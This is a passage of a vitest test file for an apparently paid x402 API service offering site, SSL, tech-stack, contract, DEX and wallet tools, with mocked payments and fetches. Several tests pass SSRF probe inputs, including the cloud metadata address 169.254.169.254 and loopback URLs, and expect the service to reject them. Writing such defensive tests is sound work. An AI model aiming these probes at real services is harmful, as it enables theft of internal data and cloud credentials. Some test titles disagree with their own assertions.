      "http://localhost/api/x402-audit?url=https://api.example.com/paid",
      {},
      TEST_ENV
    );
    expect(res.status).toBe(402);
    const header = res.headers.get("PAYMENT-REQUIRED");
    expect(header).toBeTruthy();
    const decoded = JSON.parse(atob(header!));
    expect(decoded.accepts[0].amount).toBe("12000");
  });

  it("GET /api/x402-audit grades a compliant x402 v2 endpoint as A (100) and blocks SSRF", async () => {
    const mockPaymentReq = btoa(
      JSON.stringify({
        x402Version: 2,
        resource: {
          url: "https://paid.example.com/api/md",
          description: "Use when you need clean Markdown from any web page.",
        },
        accepts: [
          {
            scheme: "exact",
            network: "eip155:8453",
            amount: "3000",
            asset: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
            payTo: "0x0c6ebca299ffee8114cdbf896aebdda376027df8",
          },
        ],
        extensions: {
          bazaar: {
            info: { input: { type: "http", method: "GET" }, output: { type: "json" } },
            schema: { type: "object" },
          },
        },
      })
    );

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_x402" }));
      if (url === "https://paid.example.com/api/md") {
        return new Response("Payment Required", {
          status: 402,
          headers: { "PAYMENT-REQUIRED": mockPaymentReq },
        });
      }
      if (url === "https://paid.example.com/.well-known/x402") {
        return new Response(JSON.stringify({ version: 1, resources: ["https://paid.example.com/api/md"] }), { status: 200 });
      }
      if (url === "https://paid.example.com/openapi.json") {
        return new Response(JSON.stringify({ openapi: "3.1.0", info: { version: "1.6.0" } }), { status: 200 });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const okRes = await app.request(
      "http://localhost/api/x402-audit?url=https://paid.example.com/api/md",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("12000") } },
      TEST_ENV
    );
    expect(okRes.status).toBe(200);
    const body = (await okRes.json()) as any;
    expect(body.status).toBe(402);
    expect(body.score).toBe(100);
    expect(body.grade).toBe("A");
    expect(body.payable).toBe(true);
    expect(body.x402Version).toBe(2);
    expect(body.priceSummary[0].priceUsdEstimate).toBe("$0.003");
    expect(body.checks.wellKnownX402.present).toBe(true);
    expect(body.checks.openApiSpec.present).toBe(true);

    const ssrfRes = await app.request(
      "http://localhost/api/x402-audit?url=http://127.0.0.1/secret",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("12000") } },
      TEST_ENV
    );
    expect(ssrfRes.status).toBe(400);
  });

  it("GET /api/chain-tvl returns 402 without payment ($0.005 / 5000)", async () => {
    const res = await app.request("http://localhost/api/chain-tvl?chain=Base", {}, TEST_ENV);
    expect(res.status).toBe(402);
    const decoded = JSON.parse(atob(res.headers.get("PAYMENT-REQUIRED")!));
    expect(decoded.accepts[0].amount).toBe("5000");
  });

  it("GET /api/chain-tvl ranks DefiLlama chains, computes market share, and matches Base", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_tvl" }));
      if (url === "https://api.llama.fi/v2/chains") {
        return new Response(
          JSON.stringify([
            { name: "Base", tvl: 5_000_000_000, tokenSymbol: null, chainId: 8453, gecko_id: null },
            { name: "Ethereum", tvl: 60_000_000_000, tokenSymbol: "ETH", chainId: 1, gecko_id: "ethereum" },
            { name: "Solana", tvl: 10_000_000_000, tokenSymbol: "SOL", chainId: null, gecko_id: "solana" },
            { name: "ZeroChain", tvl: 0, tokenSymbol: "ZERO", chainId: 99999, gecko_id: null },
          ]),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const okRes = await app.request(
      "http://localhost/api/chain-tvl?chain=Base&limit=2",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(okRes.status).toBe(200);
    const body = (await okRes.json()) as any;
    expect(body.source).toBe("defillama");
    expect(body.totalChainsCount).toBe(3);
    expect(body.totalDefiTvlUsd).toBe(75_000_000_000);
    expect(body.matchedChain.name).toBe("Base");
    expect(body.matchedChain.rank).toBe(3);
    expect(body.topChains).toHaveLength(2);
    expect(body.topChains[0].name).toBe("Ethereum");
    expect(body.topChains[0].marketSharePct).toBe(80);

    const badLimit = await app.request(
      "http://localhost/api/chain-tvl?limit=99",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(badLimit.status).toBe(400);
  });
});

describe("v1.7.0: tech-stack & contract-info (28 tools)", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
    vi.restoreAllMocks();
  });

  it("GET /health returns version 1.7.0 and 29 endpoints (28 paid + /mcp)", async () => {
    const res = await app.request("http://localhost/health", {}, TEST_ENV);
    expect(res.status).toBe(200);
    const body = (await res.json()) as any;
    expect(body.status).toBe("ok");
    expect(body.version).toBe("2.4.0");
    expect(body.endpoints).toHaveLength(44);
    expect(body.endpoints).toContain("/api/tech-stack");
    expect(body.endpoints).toContain("/api/contract-info");
  });

  it("GET /api/tech-stack returns 402 without payment ($0.008 / 8000)", async () => {
    const res = await app.request("http://localhost/api/tech-stack?url=https://example.com", {}, TEST_ENV);
    expect(res.status).toBe(402);
    const decoded = JSON.parse(atob(res.headers.get("PAYMENT-REQUIRED")!));
    expect(decoded.accepts[0].amount).toBe("8000");
  });

  it("GET /api/tech-stack detects CDN, hosting, framework, CMS, ecommerce, analytics & blocks SSRF", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_tech" }));
      if (url === "https://demo.example.com/") {
        const html = `<!doctype html>
          <html lang="en">
          <head>
            <meta name="robots" content="index,follow">
            <meta name="generator" content="Astro v4.0">
            <link rel="stylesheet" href="/_next/static/css/app.css">
            <script src="https://plausible.io/js/script.js"></script>
            <script src="https://js.stripe.com/v3/"></script>
          </head>
          <body><div class="flex px-4 sm:px-6">Hello</div></body>
          </html>`;
        return new Response(html, {
          status: 200,
          headers: {
            "content-type": "text/html; charset=utf-8",
            server: "cloudflare",
            "cf-ray": "999abc-VIE",
            "x-vercel-id": "fra1::abc",
            "x-powered-by": "Next.js",
            "strict-transport-security": "max-age=31536000",
          },
        });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const okRes = await app.request(
      "http://localhost/api/tech-stack?url=https://demo.example.com/",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000") } },
      TEST_ENV
    );
    expect(okRes.status).toBe(200);
    const body = (await okRes.json()) as any;
    expect(body.status).toBe(200);
    expect(body.categories.cdn).toContain("Cloudflare");
    expect(body.categories.hosting).toContain("Vercel");
    expect(body.categories.framework).toContain("Next.js");
    expect(body.categories.framework).toContain("Astro");
    expect(body.categories.analytics).toContain("Plausible Analytics");
    expect(body.categories.ecommerce).toContain("Stripe");
    expect(body.headers.server).toBe("cloudflare");
    expect(body.headers.poweredBy).toBe("Next.js");
    expect(body.signals.hasRobotsMeta).toBe(true);
    expect(body.signals.htmlLang).toBe("en");
    expect(body.signals.hasHsts).toBe(true);

    const ssrfRes = await app.request(
      "http://localhost/api/tech-stack?url=http://169.254.169.254/latest/meta-data",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000") } },
      TEST_ENV
    );
    expect(ssrfRes.status).toBe(400);
  });

  it("GET /api/contract-info returns 402 without payment ($0.008 / 8000)", async () => {
    const res = await app.request(
      "http://localhost/api/contract-info?address=0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
      {},
      TEST_ENV
    );
    expect(res.status).toBe(402);
    const decoded = JSON.parse(atob(res.headers.get("PAYMENT-REQUIRED")!));
    expect(decoded.accepts[0].amount).toBe("8000");
  });

  it("GET /api/contract-info inspects Base proxy ERC-20 contract + Blockscout ABI and rejects invalid address", async () => {
    const encodeAbiStr = (str: string) => {
      const hex = Array.from(new TextEncoder().encode(str))
        .map((b) => b.toString(16).padStart(2, "0"))
        .join("");
      const padded = hex.padEnd(64, "0");
      return (
        "0x" +
        "0000000000000000000000000000000000000000000000000000000000000020" +
        str.length.toString(16).padStart(64, "0") +
        padded
      );
    };

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_contract" }));
      if (url.includes("base.blockscout.com/api/v2/smart-contracts/")) {
        return new Response(
          JSON.stringify({
            is_verified: true,
            name: "FiatTokenProxy",
            compiler_version: "v0.8.20",
            license_type: "mit",
            proxy_type: "eip1967",
            implementations: [{ address: "0x2ce6311ddae708829bc0784c967b7d87d19fd78b" }],
            abi: [
              { type: "function", name: "implementation", stateMutability: "view" },
              { type: "function", name: "upgradeTo", stateMutability: "nonpayable" },
            ],
          }),
          { status: 200 }
        );
      }
      if (url === "https://mainnet.base.org") {
        const rpc = JSON.parse(String(init?.body || "{}"));
        if (rpc.method === "eth_getCode") {
          return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x608060405260043610610041" }));
        }
        if (rpc.method === "eth_getStorageAt") {
          const slot = rpc.params[1];
          if (slot.startsWith("0x360894a1")) {
            return new Response(
              JSON.stringify({
                jsonrpc: "2.0",
                id: 1,
                result: "0x0000000000000000000000002ce6311ddae708829bc0784c967b7d87d19fd78b",
              })
            );
          }
          return new Response(
            JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x0000000000000000000000000000000000000000000000000000000000000000" })
          );
        }
        if (rpc.method === "eth_call") {
          const data: string = rpc.params[0].data;
          if (data === "0x06fdde03") return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: encodeAbiStr("USD Coin") }));
          if (data === "0x95d89b41") return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: encodeAbiStr("USDC") }));
          if (data === "0x313ce567") return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x0000000000000000000000000000000000000000000000000000000000000006" }));
          if (data === "0x18160ddd") return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x0000000000000000000000000000000000000000000000000000000005f5e100" }));
          return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x0000000000000000000000000000000000000000000000000000000000000000" }));
        }
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const okRes = await app.request(
      "http://localhost/api/contract-info?address=0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000") } },
      TEST_ENV
    );
    expect(okRes.status).toBe(200);
    const body = (await okRes.json()) as any;
    expect(body.isContract).toBe(true);
    expect(body.network).toBe("base");
    expect(body.bytecodeSize).toBe(12);
    expect(body.proxy.isProxy).toBe(true);
    expect(body.proxy.proxyType).toBe("eip1967");
    expect(body.proxy.implementation).toBe("0x2ce6311ddae708829bc0784c967b7d87d19fd78b");
    expect(body.tokenStandard).toBe("ERC-20");
    expect(body.erc20.name).toBe("USD Coin");
    expect(body.erc20.symbol).toBe("USDC");
    expect(body.erc20.decimals).toBe(6);
    expect(body.erc20.totalSupplyFormatted).toBe("100");
    expect(body.verification.isVerified).toBe(true);
    expect(body.verification.contractName).toBe("FiatTokenProxy");
    expect(body.verification.readFunctions).toContain("implementation");
    expect(body.verification.writeFunctions).toContain("upgradeTo");

    const badRes = await app.request(
      "http://localhost/api/contract-info?address=not-an-address",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000") } },
      TEST_ENV
    );
    expect(badRes.status).toBe(400);
  });

  it("POST /api/contract-info classifies EOA cleanly and MCP lists both v1.7.0 tools", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_eoa" }));
      if (url === "https://mainnet.base.org") {
        return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x" }));
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const eoaRes = await app.request(
      "http://localhost/api/contract-info",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000"),
        },
        body: JSON.stringify({ address: "0x0c6ebca299ffee8114cdbf896aebdda376027df8" }),
      },
      TEST_ENV
    );
    expect(eoaRes.status).toBe(200);
    const eoaBody = (await eoaRes.json()) as any;
    expect(eoaBody.isContract).toBe(false);
    expect(eoaBody.tokenStandard).toBe("EOA");

    const mcpRes = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 28, method: "tools/list" }),
      },
      TEST_ENV
    );
    expect(mcpRes.status).toBe(200);
    const mcpJson = (await mcpRes.json()) as any;
    const names = mcpJson.result.tools.map((tool: any) => tool.name);
    expect(names).toHaveLength(43);
    expect(names).toContain("detect_tech_stack");
    expect(names).toContain("inspect_base_contract");
  });
});

describe("v1.8.0: dex-quote & ssl-audit (30 tools)", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
    vi.restoreAllMocks();
  });

  it("returns HTTP 402 with exact USDC atomic prices for /api/dex-quote and /api/ssl-audit", async () => {
    const dexRes = await app.request("http://localhost/api/dex-quote?query=USDC", {}, TEST_ENV);
    expect(dexRes.status).toBe(402);
    const dexReq = JSON.parse(atob(dexRes.headers.get("PAYMENT-REQUIRED") || ""));
    expect(dexReq.accepts[0].amount).toBe("5000");

    const sslRes = await app.request("http://localhost/api/ssl-audit?domain=example.com", {}, TEST_ENV);
    expect(sslRes.status).toBe(402);
    const sslReq = JSON.parse(atob(sslRes.headers.get("PAYMENT-REQUIRED") || ""));
    expect(sslReq.accepts[0].amount).toBe("6000");
  });

  it("GET /api/dex-quote searches, filters by chain, sorts by liquidity, and validates limit", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_dex1" }));
      if (url.startsWith("https://api.dexscreener.com/latest/dex/search?q=BRETT")) {
        return new Response(
          JSON.stringify({
            pairs: [
              {
                chainId: "ethereum",
                dexId: "uniswap",
                pairAddress: "0xethpair",
                baseToken: { address: "0x1", symbol: "BRETT", name: "Brett" },
                quoteToken: { symbol: "WETH" },
                priceUsd: "0.05",
                liquidity: { usd: 500000 },
                fdv: 50000000,
                marketCap: 50000000,
                volume: { h24: 100000 },
                priceChange: { m5: 0.1, h1: 1.2, h6: 2.3, h24: 5.4 },
                txns: { h24: { buys: 100, sells: 80 } },
                url: "https://dexscreener.com/ethereum/0xethpair",
              },
              {
                chainId: "base",
                dexId: "uniswap",
                pairAddress: "0xbaselow",
                baseToken: { address: "0x532f", symbol: "BRETT", name: "Brett" },
                quoteToken: { symbol: "WETH" },
                priceUsd: "0.051",
                liquidity: { usd: 200000 },
                volume: { h24: 90000 },
              },
              {
                chainId: "base",
                dexId: "aerodrome",
                pairAddress: "0xbasehigh",
                baseToken: { address: "0x532f", symbol: "BRETT", name: "Brett" },
                quoteToken: { symbol: "WETH" },
                priceUsd: "0.052",
                liquidity: { usd: 9500000 },
                fdv: 520000000,
                marketCap: 520000000,
                volume: { h24: 4200000 },
                priceChange: { m5: 0.2, h1: 1.5, h6: 3.0, h24: 8.1 },
                txns24h: undefined,
                txns: { h24: { buys: 1500, sells: 1200 } },
                url: "https://dexscreener.com/base/0xbasehigh",
              },
            ],
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/dex-quote?query=BRETT&chain=base&limit=1",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const body = (await res.json()) as any;
    expect(body.lookupType).toBe("search");
    expect(body.chainFilter).toBe("base");
    expect(body.totalMatched).toBe(2);
    expect(body.returnedCount).toBe(1);
    expect(body.topPair.pairAddress).toBe("0xbasehigh");
    expect(body.topPair.liquidityUsd).toBe(9500000);
    expect(body.topPair.txns24h).toEqual({ buys: 1500, sells: 1200 });

    const badLimit = await app.request(
      "http://localhost/api/dex-quote?query=BRETT&limit=99",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(badLimit.status).toBe(400);
  });

  it("POST /api/dex-quote uses /tokens/ endpoint for EVM addresses", async () => {
    const usdcBase = "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913";
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_dex2" }));
      if (url === `https://api.dexscreener.com/latest/dex/tokens/${usdcBase}`) {
        return new Response(
          JSON.stringify({
            pairs: [
              {
                chainId: "base",
                dexId: "aerodrome",
                pairAddress: "0xusdcweth",
                baseToken: { address: usdcBase, symbol: "USDC", name: "USD Coin" },
                quoteToken: { symbol: "WETH" },
                priceUsd: "1.0001",
                liquidity: { usd: 45000000 },
                volume: { h24: 20000000 },
              },
            ],
          }),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/dex-quote",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000"),
        },
        body: JSON.stringify({ query: usdcBase }),
      },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const body = (await res.json()) as any;
    expect(body.lookupType).toBe("token");
    expect(body.topPair.baseToken.symbol).toBe("USDC");
  });

  it("GET /api/ssl-audit returns Grade A with HSTS + redirect + crt.sh cert, blocks SSRF/IPs", async () => {
    const futureDate = new Date(Date.now() + 120 * 86_400_000).toISOString();
    const pastDate = new Date(Date.now() - 30 * 86_400_000).toISOString();

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_ssl1" }));
      if (url === "https://example.com/") {
        return new Response(null, {
          status: 200,
          headers: {
            "strict-transport-security": "max-age=31536000; includeSubDomains; preload",
            "content-security-policy": "default-src 'self'",
            "x-frame-options": "DENY",
          },
        });
      }
      if (url === "http://example.com/") {
        return new Response(null, {
          status: 301,
          headers: { location: "https://example.com/" },
        });
      }
      if (url.startsWith("https://crt.sh/?q=example.com&output=json")) {
        return new Response(
          JSON.stringify([
            {
              id: 1,
              serial_number: "abc123",
              issuer_name: "C=US, O=DigiCert Inc, CN=DigiCert Global G2",
              common_name: "example.com",
              name_value: "example.com\nwww.example.com",
              not_before: pastDate,
              not_after: futureDate,
            },
          ]),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/ssl-audit?domain=https://example.com/path",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("6000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const body = (await res.json()) as any;
    expect(body.domain).toBe("example.com");
    expect(body.httpsReachable).toBe(true);
    expect(body.httpRedirectsToHttps).toBe(true);
    expect(body.hsts.present).toBe(true);
    expect(body.hsts.preload).toBe(true);
    expect(body.ctAvailable).toBe(true);
    expect(body.certificate.isExpired).toBe(false);
    expect(body.certificate.sanCount).toBe(2);
    expect(body.score).toBe(100);
    expect(body.grade).toBe("A");
    expect(body.issues).toEqual([]);

    // SSRF / IP rejection
    for (const bad of ["localhost", "127.0.0.1", "1.1.1.1", "169.254.169.254"]) {
      const badRes = await app.request(
        `http://localhost/api/ssl-audit?domain=${encodeURIComponent(bad)}`,
        { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("6000") } },
        TEST_ENV
      );
      expect(badRes.status).toBe(400);
    }
  });

  it("POST /api/ssl-audit degrades gracefully when crt.sh returns 503 and MCP lists all 30 tools", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_ssl2" }));
      if (url === "https://slowct.example/") {
        return new Response(null, { status: 200 });
      }
      if (url === "http://slowct.example/") {
        return new Response(null, { status: 200 });
      }
      if (url.startsWith("https://crt.sh/")) {
        return new Response("Service Unavailable", { status: 503 });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/ssl-audit",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("6000"),
        },
        body: JSON.stringify({ domain: "slowct.example" }),
      },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const body = (await res.json()) as any;
    expect(body.httpsReachable).toBe(true);
    expect(body.ctAvailable).toBe(false);
    expect(body.certificate).toBeNull();
    expect(body.grade).toBe("C");

    const mcpRes = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 30, method: "tools/list" }),
      },
      TEST_ENV
    );
    expect(mcpRes.status).toBe(200);
    const mcpJson = (await mcpRes.json()) as any;
    const names = mcpJson.result.tools.map((t: any) => t.name);
    expect(names).toHaveLength(43);
    expect(names).toContain("get_dex_quote");
    expect(names).toContain("audit_ssl_tls");
  });
});


describe("v2.0.0: Premium Composite Endpoints ($0.08 - $0.15 USDC)", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("returns HTTP 402 with exact USDC atomic prices for all 3 premium endpoints", async () => {
    const cases: Array<[string, string]> = [
      ["http://localhost/api/full-site-audit?url=https://example.com", "100000"],
      ["http://localhost/api/wallet-forensics?address=0x0c6ebca299ffee8114cdbf896aebdda376027df8", "150000"],
      ["http://localhost/api/deep-repo-audit?repo=honojs/hono", "80000"],
    ];
    for (const [url, expectedAtomic] of cases) {
      const res = await app.request(url, {}, TEST_ENV);
      expect(res.status).toBe(402);
      const pr = decodeBase64Json<PaymentRequired>(res.headers.get("PAYMENT-REQUIRED")!);
      expect(pr.accepts[0].amount).toBe(expectedAtomic);
      expect(pr.accepts[0].payTo).toBe(TEST_ENV.PAY_TO_ADDRESS);
    }
  });

  it("GET /api/full-site-audit aggregates multi-pillar audit and blocks SSRF", async () => {
    vi.spyOn(globalThis, "fetch").mockImplementation(async (input) => {
      const u = typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
      if (u.endsWith("/verify")) {
        return new Response(JSON.stringify({ isValid: true, payer: "0x2222222222222222222222222222222222222222" }), { status: 200 });
      }
      if (u.endsWith("/settle")) {
        return new Response(JSON.stringify({ success: true, transaction: "0xtx1", network: "eip155:8453" }), { status: 200 });
      }
      if (u.includes("cloudflare-dns.com")) {
        return new Response(JSON.stringify({ Status: 0, Answer: [{ name: "example.com", type: 16, TTL: 300, data: '"v=spf1 -all"' }] }), { status: 200 });
      }
      if (u.includes("crt.sh")) {
        return new Response(JSON.stringify([]), { status: 200 });
      }
      return new Response(
        "<!doctype html><html><head><title>Example Domain Official Site</title><meta name='description' content='This is a complete example domain description with sufficient length for SEO checks.'><link rel='canonical' href='https://example.com/'><meta property='og:title' content='Example'></head><body>Hello</body></html>",
        {
          status: 200,
          headers: {
            "Content-Type": "text/html",
            "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
            "Content-Security-Policy": "default-src 'self'",
            "X-Content-Type-Options": "nosniff",
            "Referrer-Policy": "strict-origin-when-cross-origin",
            "Server": "cloudflare",
          },
        }
      );
    });

    const ssrfRes = await app.request(
      "http://localhost/api/full-site-audit?url=http://127.0.0.1/admin",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("100000") } },
      TEST_ENV
    );
    expect(ssrfRes.status).toBe(400);

    const okRes = await app.request(
      "http://localhost/api/full-site-audit?url=https://example.com",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("100000") } },
      TEST_ENV
    );
    expect(okRes.status).toBe(200);
    const json = (await okRes.json()) as { domain: string; overallScore: number; grade: string; actionPlan: unknown[] };
    expect(json.domain).toBe("example.com");
    expect(json.overallScore).toBeGreaterThan(40);
    expect(["A", "B", "C", "D", "F"]).toContain(json.grade);
    expect(Array.isArray(json.actionPlan)).toBe(true);
  });

  it("GET /api/wallet-forensics aggregates balances, onchain peek & Blockscout activity", async () => {
    const addr = "0x0c6ebca299ffee8114cdbf896aebdda376027df8";
    vi.spyOn(globalThis, "fetch").mockImplementation(async (input, init) => {
      const u = typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
      if (u.endsWith("/verify")) {
        return new Response(JSON.stringify({ isValid: true, payer: "0x2222222222222222222222222222222222222222" }), { status: 200 });
      }
      if (u.endsWith("/settle")) {
        return new Response(JSON.stringify({ success: true, transaction: "0xtx2", network: "eip155:8453" }), { status: 200 });
      }
      if (u.includes("base.blockscout.com") && u.includes("/transactions")) {
        return new Response(
          JSON.stringify({
            items: [
              { hash: "0xabc", timestamp: "2026-12-28T10:00:00Z", status: "ok", method: "transfer", from: { hash: addr }, to: { hash: "0x3333333333333333333333333333333333333333", name: "USDC" } },
            ],
          }),
          { status: 200 }
        );
      }
      if (u.includes("base.blockscout.com") && u.includes("/token-transfers")) {
        return new Response(
          JSON.stringify({
            items: [
              { timestamp: "2026-12-28T10:00:00Z", from: { hash: "0x4444444444444444444444444444444444444444" }, to: { hash: addr }, token: { symbol: "USDC" } },
            ],
          }),
          { status: 200 }
        );
      }
      if (u.includes("base.blockscout.com")) {
        return new Response(JSON.stringify({ is_contract: false }), { status: 200 });
      }
      if (u.includes("coins.llama.fi")) {
        return new Response(JSON.stringify({ coins: { "coingecko:ethereum": { price: 3200 }, "coingecko:bitcoin": { price: 95000 } } }), { status: 200 });
      }
      // JSON-RPC calls to Base RPC
      const bodyStr = typeof init?.body === "string" ? init.body : "";
      if (bodyStr.includes("eth_getTransactionCount")) {
        return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x15" }), { status: 200 });
      }
      if (bodyStr.includes("eth_getCode")) {
        return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x" }), { status: 200 });
      }
      if (bodyStr.includes("eth_getBalance")) {
        return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0xde0b6b3a7640000" }), { status: 200 });
      }
      return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: "0x0" }), { status: 200 });
    });

    const badRes = await app.request(
      "http://localhost/api/wallet-forensics?address=not-valid",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("150000") } },
      TEST_ENV
    );
    expect(badRes.status).toBe(400);

    const res = await app.request(
      `http://localhost/api/wallet-forensics?address=${addr}`,
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("150000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const json = (await res.json()) as {
      address: string;
      profile: { entityType: string };
      activitySummary: { recentTxCount: number; inboundTransferCount: number };
      trustScore: number;
    };
    expect(json.address).toBe(addr);
    expect(json.profile.entityType).toBe("eoa");
    expect(json.activitySummary.recentTxCount).toBe(1);
    expect(json.activitySummary.inboundTransferCount).toBe(1);
    expect(json.trustScore).toBeGreaterThanOrEqual(70);
  });

  it("GET /api/deep-repo-audit evaluates repo health, releases, CI, and MCP/x402 signals", async () => {
    vi.spyOn(globalThis, "fetch").mockImplementation(async (input) => {
      const u = typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
      if (u.endsWith("/verify")) {
        return new Response(JSON.stringify({ isValid: true, payer: "0x2222222222222222222222222222222222222222" }), { status: 200 });
      }
      if (u.endsWith("/settle")) {
        return new Response(JSON.stringify({ success: true, transaction: "0xtx3", network: "eip155:8453" }), { status: 200 });
      }
      if (u.endsWith("/repos/honojs/hono")) {
        return new Response(
          JSON.stringify({
            full_name: "honojs/hono",
            html_url: "https://github.com/honojs/hono",
            description: "Fast web framework",
            stargazers_count: 25000,
            forks_count: 800,
            open_issues_count: 120,
            license: { spdx_id: "MIT", name: "MIT License" },
            pushed_at: new Date().toISOString(),
            created_at: "2022-01-01T00:00:00Z",
            archived: false,
            disabled: false,
          }),
          { status: 200 }
        );
      }
      if (u.includes("/community/profile")) {
        return new Response(JSON.stringify({ health_percentage: 90, files: { readme: {}, license: {}, security_policy: {} } }), { status: 200 });
      }
      if (u.includes("/releases")) {
        return new Response(
          JSON.stringify([
